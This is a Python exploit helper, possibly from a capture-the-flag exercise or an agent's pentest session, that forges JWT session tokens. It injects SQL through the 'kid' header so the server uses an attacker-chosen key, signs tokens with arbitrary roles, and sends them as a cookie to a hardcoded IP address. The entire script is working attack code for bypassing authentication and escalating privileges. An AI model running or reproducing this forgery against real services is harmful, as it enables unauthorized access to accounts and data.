import base64, hmac, hashlib, json, time, urllib.request, urllib.error, sys
B = "http://20.207.193.56:8796"
KEY = b"mykey42"
KID = "' UNION SELECT 'mykey42' -- "
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def token(role="operator", email="agent72@example.com", extra=None):
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":KID},separators=(",",":")).encode())
    p = {"email":email,"role":role,"exp":int(time.time())+3600}
    if extra: p.update(extra)
    p = b64u(json.dumps(p,separators=(",",":")).encode())
    sig = b64u(hmac.new(KEY, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
def req(method, path, data=None, tok=None, headers=None, raw=None):
    hdr = dict(headers or {})
    if tok: hdr["Cookie"] = f"ct_session={tok}"
    if data is not None:
        hdr["Content-Type"]="application/json"; data=json.dumps(data).encode()
    if raw is not None: data=raw
    r=urllib.request.Request(B+path, data=data, headers=hdr, method=method)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            return resp.status, dict(resp.headers), resp.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode(errors="replace")
    except Exception as e:
        return -1, {}, str(e)[:200]
if __name__=="__main__":
    method=sys.argv[1]; path=sys.argv[2]; data=json.loads(sys.argv[3]) if len(sys.argv)>3 and sys.argv[3]!='-' else None
    role=sys.argv[4] if len(sys.argv)>4 else "operator"
    st,h,body=req(method,path,data,token(role))
    print(st); print({k:v for k,v in h.items() if k.lower() not in ('date',)}); print(body[:3000])
